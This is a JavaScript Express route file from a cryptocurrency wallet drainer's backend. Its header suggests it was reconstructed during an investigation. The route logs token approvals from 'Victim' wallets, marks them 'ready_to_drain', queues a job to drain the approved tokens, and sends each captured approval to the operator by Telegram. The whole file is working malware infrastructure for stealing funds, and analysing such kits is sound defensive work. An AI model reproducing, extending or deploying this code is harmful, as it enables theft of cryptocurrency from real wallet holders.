/**
 * ROUTE: POST /api/approvals — Approval transaction recorded
 * CONFIRMED — Evidence: approval_tracking_and_draining_code.md (line 59+).
 */
const router = require("express").Router();
const Victim = require("../models/Victim");
const { addDrainJob } = require("../queues/drain-queue");
const { notifyTelegram } = require("../utils/telegram-notify");

router.post("/", async (req, res) => {
  try {
    const { wallet_address, token_contract, spender, amount, token_type, tx_hash, chain_id } = req.body;

    const victim = await Victim.findOne({
      wallet_address: wallet_address.toLowerCase(),
      chain_id
    });

    if (!victim) return res.status(404).json({ error: "Victim not found" });

    const approval = {
      token_contract,
      spender,
      amount,
      token_type,
      chain_id,
      transaction_hash: tx_hash || null,
      status: "ready_to_drain",
      approved_at: new Date()
    };

    victim.approvals.push(approval);
    victim.status = "ready_to_drain";
    await victim.save();

    const approvalId = victim.approvals[victim.approvals.length - 1]._id;

    await addDrainJob({
      victim_id: victim._id,
      approval_id: approvalId,
      wallet_address: victim.wallet_address,
      token_contract,
      amount,
      token_type,
      chain_id
    });

    await notifyTelegram(
      `Approval captured: ${token_type} ${token_contract}\n` +
      `Victim: ${wallet_address}\nChain: ${chain_id}\nTx: ${tx_hash || "pending"}`
    );

    res.json({ status: "logged", approval_id: approvalId });
  } catch (err) {
    console.error("[approvals]", err.message);
    res.status(500).json({ error: "Internal error" });
  }
});

module.exports = router;
